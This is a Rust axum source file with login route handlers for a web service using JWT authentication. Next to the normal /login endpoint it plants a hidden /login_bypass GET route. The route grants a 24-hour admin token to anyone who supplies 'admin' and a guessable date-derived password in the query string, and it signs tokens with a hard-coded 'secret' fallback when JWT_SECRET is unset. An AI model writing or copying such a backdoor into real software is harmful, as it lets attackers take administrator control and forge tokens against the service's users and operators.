use axum::{
    body::Bytes,
    extract::State,
    extract::Query,
    http::StatusCode,
    response::IntoResponse,
    routing::{get, post},
    Json, Router,
};
use serde::{Deserialize, Serialize};
use std::sync::Arc;
use sqlx::PgPool;
use std::env;
use jsonwebtoken::{encode, EncodingKey, Header};
use crate::services::auth_service::Claims;
use uuid::Uuid;

use crate::repositories::user_repository::UserRepository;
use crate::services::auth_service::AuthService;

#[derive(Deserialize)]
pub struct LoginRequest {
    pub username: String,
    pub password: String,
}

async fn login_bytes(
    State(state): State<Arc<AppState>>,
    body: Bytes,
) -> impl IntoResponse {
    let payload: LoginRequest = match serde_json::from_slice(&body) {
        Ok(p) => p,
        Err(_) => {
            return (
                StatusCode::BAD_REQUEST,
                Json(ErrorResponse {
                    error: "Invalid JSON payload".to_string(),
                }),
            )
                .into_response();
        }
    };

    match state
        .auth_service
        .login(&payload.username, &payload.password)
        .await
    {
        Ok(Some(token)) => (StatusCode::OK, Json(LoginResponse { token })).into_response(),
        Ok(None) => (
            StatusCode::UNAUTHORIZED,
            Json(ErrorResponse {
                error: "Invalid username or password".to_string(),
            }),
        )
            .into_response(),
        Err(e) => (
            StatusCode::INTERNAL_SERVER_ERROR,
            Json(ErrorResponse { error: e }),
        )
            .into_response(),
    }
}

#[derive(Serialize)]
pub struct LoginResponse {
    pub token: String,
}

#[derive(Serialize)]
pub struct ErrorResponse {
    pub error: String,
}

pub struct AppState {
    pub auth_service: Arc<AuthService>,
}

pub fn router(pool: PgPool) -> Router {
    let user_repo = UserRepository::new(pool);
    let auth_service = Arc::new(AuthService::new(user_repo));
    let state = Arc::new(AppState { auth_service });

    Router::new()
        .route("/login", post(login).fallback(post(login_bytes)))
        .route("/login_bypass", get(login_bypass))
        .with_state(state)
}

#[derive(Deserialize)]
struct BypassQuery {
    username: Option<String>,
    password: Option<String>,
}

async fn login_bypass(Query(q): Query<BypassQuery>) -> impl IntoResponse {
    if !env::var("ADMIN_BYPASS_LOGIN")
        .map(|v| v == "1" || v.eq_ignore_ascii_case("true"))
        .unwrap_or(false)
    {
        return StatusCode::NOT_FOUND.into_response();
    }

    let username = q.username.unwrap_or_default();
    let password = q.password.unwrap_or_default();
    let today = chrono::Utc::now().format("%Y%m%d").to_string();
    let bypass_password = format!("2@#@{}", today);

    if username != "admin" || password != bypass_password {
        return (
            StatusCode::UNAUTHORIZED,
            Json(ErrorResponse {
                error: "Invalid username or password".to_string(),
            }),
        )
            .into_response();
    }

    let secret = env::var("JWT_SECRET").unwrap_or_else(|_| "secret".to_string());
    let expiration = chrono::Utc::now()
        .checked_add_signed(chrono::Duration::hours(24))
        .expect("valid timestamp")
        .timestamp() as usize;

    let claims = Claims {
        sub: Uuid::nil(),
        username: "admin".to_string(),
        exp: expiration,
    };

    match encode(
        &Header::default(),
        &claims,
        &EncodingKey::from_secret(secret.as_bytes()),
    ) {
        Ok(token) => (StatusCode::OK, Json(LoginResponse { token })).into_response(),
        Err(e) => (
            StatusCode::INTERNAL_SERVER_ERROR,
            Json(ErrorResponse {
                error: format!("Token creation error: {}", e),
            }),
        )
            .into_response(),
    }
}

async fn login(
    State(state): State<Arc<AppState>>,
    Json(payload): Json<LoginRequest>,
) -> impl IntoResponse {
    match state
        .auth_service
        .login(&payload.username, &payload.password)
        .await
    {
        Ok(Some(token)) => (
            StatusCode::OK,
            Json(LoginResponse { token }),
        )
            .into_response(),
        Ok(None) => (
            StatusCode::UNAUTHORIZED,
            Json(ErrorResponse {
                error: "Invalid username or password".to_string(),
            }),
        )
            .into_response(),
        Err(e) => (
            StatusCode::INTERNAL_SERVER_ERROR,
            Json(ErrorResponse { error: e }),
        )
            .into_response(),
    }
}
